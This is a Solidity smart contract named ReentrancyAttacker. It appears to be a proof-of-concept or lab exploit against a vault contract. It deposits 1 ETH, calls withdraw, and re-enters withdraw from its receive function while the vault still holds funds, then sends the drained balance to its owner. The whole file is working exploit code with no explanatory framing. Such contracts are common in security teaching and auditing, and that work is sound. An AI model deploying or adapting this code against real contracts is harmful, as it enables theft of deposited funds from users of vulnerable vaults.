// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

contract ReentrancyAttacker {
    IVault public immutable vault;
    address public immutable owner;

    constructor(address _vault) {
        vault = IVault(_vault);
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.sender == owner, "Not owner");
        require(msg.value == 1 ether, "Send 1 ETH");

        vault.deposit{value: 1 ether}();
        vault.withdraw();
    }

    function collect() external {
        require(msg.sender == owner, "Not owner");

        (bool success,) = payable(owner).call{value: address(this).balance}("");
        require(success, "Transfer failed");
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();
        }
    }
}
